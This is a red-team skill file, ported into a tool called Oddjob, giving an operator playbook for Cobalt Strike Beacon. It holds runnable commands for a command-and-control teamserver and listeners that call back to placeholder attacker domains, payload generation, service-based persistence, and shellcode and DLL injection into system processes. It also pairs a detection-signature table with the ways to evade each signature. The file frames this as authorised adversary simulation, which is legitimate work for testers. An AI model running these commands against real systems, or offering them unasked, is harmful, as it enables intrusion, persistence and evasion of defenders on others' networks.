---
name: "Cobalt Strike Beacon Operations"
description: "Cobalt Strike Beacon Operations"
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# Cobalt Strike Beacon Operations

## Quick Reference

```bash
# Start teamserver

# Connect client
./cobaltstrike

# Generate stageless HTTPS Beacon (CLI)
./pegen --os windows --arch x64 --listener https-beacon --format exe --output ./exploit/beacon.exe

# List active Beacons (Aggressor console)
beacon_ids()
```

## MITRE ATT&CK Mapping

| Technique | ID | Usage in Skill |
|-----------|----|----------------|
| Application Layer Protocol: Web Protocols | T1071.001 | HTTPS/HTTP Beacon traffic |
| Encrypted Channel: Symmetric Cryptography | T1573.001 | AES-256 encrypted C2 comms |
| Non-Application Layer Protocol | T1095 | Raw TCP/SMB Beacon channels |
| Protocol Tunneling | T1572 | DNS tunneling, SMB named pipe chaining |

## 1. Teamserver Setup

The teamserver is the Cobalt Strike operator backend. All Beacons call back to it through configured listeners.

```bash
cd /opt/cobaltstrike
./teamserver <TEAMSERVER_IP> <SHARED_PASSWORD> ./profiles/amazon.profile

# Start on a non-default port
./teamserver <TEAMSERVER_IP> <SHARED_PASSWORD> ./profiles/amazon.profile 50050

# Verify teamserver is listening
ss -tlnp | grep -E '(50050|443)'
```

- Never expose the teamserver port directly to the internet — use a redirector
- Use a unique password per engagement; avoid defaults
- Bind the management port to localhost or VPN interface only

## 2. Listener Configuration

### HTTPS Listener
```
# Cobalt Strike GUI: Cobalt Strike > Listeners > Add
# Name:    https-beacon
# Payload: Beacon HTTPS
# Host:    <C2_DOMAIN>
# Port:    443
# Beacons: <C2_DOMAIN>
# Profile: (loaded at teamserver start)
```

### DNS Listener
```
# Name:    dns-beacon
# Payload: Beacon DNS
# Host:    ns1.<C2_DOMAIN>
# Beacons: <C2_DOMAIN>
# Port:    53
# NS Response: <TEAMSERVER_IP>
#
# Required DNS records:
#   A    ns1.<C2_DOMAIN>  ->  <TEAMSERVER_IP>
#   NS   c2.<C2_DOMAIN>   ->  ns1.<C2_DOMAIN>
```

### SMB Listener (Peer-to-Peer)
```
# Name:    smb-beacon
# Payload: Beacon SMB
# Pipename: \\.\pipe\msagent_<RANDOM>
#
# SMB Beacons chain through an egress Beacon — no direct internet required.
# Use for lateral movement inside segmented networks.
```

### TCP Listener (Bind/Reverse)
```
# Name:    tcp-bind
# Payload: Beacon TCP (Bind)
# Port:    4444
#
# The parent Beacon connects to the child — useful when the child
# cannot initiate outbound connections.
```

## 3. Beacon Generation

### Staged Payloads
```bash
# GUI: Attacks > Packages > Windows Executable
# Listener:  https-beacon
# Output:    Windows EXE
# x64:       checked
# Smaller initial payload — fetches full Beacon from listener on execution.
# WARNING: staging traffic is signatured; prefer stageless in mature environments.
```

### DLL Payloads (Sideloading)
```bash
# Attacks > Packages > Windows DLL
# Listener:  https-beacon
# x64:       checked
# Save to:   ./exploit/beacon.dll

# Execute via sideloading or rundll32
# rundll32.exe beacon.dll,StartW
```

### Service EXE (Persistence)
```bash
# Attacks > Packages > Windows Service EXE
# Listener:  https-beacon
# x64:       checked
# Registers as a Windows service for persistence via:
#   sc create <NAME> binPath= "C:\path\to\svc_beacon.exe" start= auto
```

## 5. Sleep and Jitter Configuration

```
# Interactive (risky — high beacon rate)
sleep 0

# Low-and-slow recon phase
sleep 300 50          # 5 min +-50% jitter = 150-450 sec intervals

# Standard operations
sleep 60 37           # 60 sec +-37% jitter

# Long-haul persistence
sleep 3600 80         # 1 hour +-80% jitter = 12 min to 1h48m
```

**Guidance:**
| Phase | Sleep (sec) | Jitter (%) | Rationale |
|-------|-------------|------------|-----------|
| Active operations | 10–30 | 20–40 | Responsiveness with some variation |
| Persistence / dormant | 1800–86400 | 50–80 | Minimize traffic, maximize dwell |
| Interactive tasking | 0 (session mode) | — | Only for time-critical ops, revert after |

## 6. Process Injection

### Fork & Run (Default)
```
# Beacon spawns a sacrificial process, injects code, collects output, kills process.
# Controlled by spawnto_x86/x64 in profile.

# Override per-command:
spawnto x64 %windir%\sysnative\RuntimeBroker.exe
```

### Inline Execution (BOF)
```
# BOFs execute in Beacon's own process — no new process, no fork.

inline-execute ./bofs/whoami.o
```

### Manual Injection
```
# Inject Beacon shellcode into a running process
inject <PID> x64 https-beacon

# Shinject — inject arbitrary shellcode
shinject <PID> x64 ./exploit/shellcode.bin

# DLL injection
dllinject <PID> ./exploit/beacon.dll
```

```
# Spawn a suspended process and replace its image
# Target process: svchost.exe, RuntimeBroker.exe, or similar long-lived system process
```

| Process | Risk | Notes |
|---------|------|-------|
| `svchost.exe` | Low (if spawned correctly) | Must run as SYSTEM with correct parent |
| `RuntimeBroker.exe` | Low | Normal user-level process |
| `dllhost.exe` | Low | COM surrogate, common |
| `notepad.exe` | Medium | Users notice open windows |
| `powershell.exe` | High | Heavily monitored by EDR |

## 7. Arsenal Kit Integration

The Arsenal kit provides source-level customization of Cobalt Strike's built-in capabilities.

```bash
# Build custom artifacts (shellcode loaders, DLLs)
cd /opt/cobaltstrike/arsenal-kit/kits/artifact
./build.sh pipe VirtualAlloc 310272 5 false false ./arsenal/artifact

# Build custom resource kit (PowerShell templates, HTA, VBA)
cd /opt/cobaltstrike/arsenal-kit/kits/resource
./build.sh ./arsenal/resource

# Build custom process-inject kit
cd /opt/cobaltstrike/arsenal-kit/kits/process_inject
./build.sh ./arsenal/process_inject

# Load customized kits via Aggressor
# In Script Console:
load("./arsenal/artifact/artifact.cna")
load("./arsenal/resource/resources.cna")
load("./arsenal/process_inject/process_inject.cna")
```

## Detection Signatures

| Indicator | Pattern | Mitigation |
|-----------|---------|------------|
| Checksum8 staging URI | URI where `checksum8(uri) == 92` (x86) or `93` (x64) | Disable staging (`host_stage "false"`) |
| Beacon metadata | XOR-encoded cookie in HTTP GET | Custom metadata transform in profile |
| Default TLS cert | Serial `146473198` / Issuer "Major Cobalt Strike" | Valid cert or custom `https-certificate` |
| Sleep pattern | Consistent interval with fixed jitter | Randomize sleep values per phase |
| Named pipe impersonation | `ImpersonateNamedPipeClient` calls | Unique pipe names, limit lateral SMB usage |

## Error Handling & Edge Cases

| Issue | Symptom | Resolution |
|-------|---------|------------|
| c2lint fails | `Profile failed validation` | Fix syntax; ensure all blocks have matching braces |
| Beacon won't call back | No sessions appear | Verify listener port open, DNS resolves, redirector forwards correctly |
| Staging blocked | `HTTP 404` on stager URI | Defender blocking checksum8 URI; switch to stageless |
| Process injection fails | `Could not inject` | Target process arch mismatch (x86 vs x64) or protected process |
| SMB Beacon unreachable | `could not connect to pipe` | Firewall blocking port 445 or pipe name changed |

## Decision Gate

```
├── YES
│   ├── Use stageless payloads with host_stage=false
│   ├── BOFs over fork-and-run for post-exploitation
│   ├── Profile mimicking high-volume site (CDN, SaaS)
├── NO (limited monitoring)
│   ├── Standard HTTPS listener with moderate profile
│   ├── Fork-and-run acceptable for speed
└── INTERNAL PIVOT (post-initial-access)
    ├── SMB Beacon for peer-to-peer chaining
    ├── TCP bind Beacon for segmented networks
    └── Named pipe customization required
```

## Tools & Resources

| Tool | Purpose | Source |
|------|---------|--------|
| Cobalt Strike | Adversary simulation platform | https://www.cobaltstrike.com/ |
| Arsenal Kit | Source-level CS customization | Included with CS license |
| BOF.NET | .NET BOF execution | https://github.com/CCob/BOF.NET |
| CS-Situational-Awareness-BOF | Recon BOFs | https://github.com/trustedsec/CS-Situational-Awareness-BOF |
| Cobalt Strike Community Kit | Community extensions | https://cobalt-strike.github.io/community_kit/ |
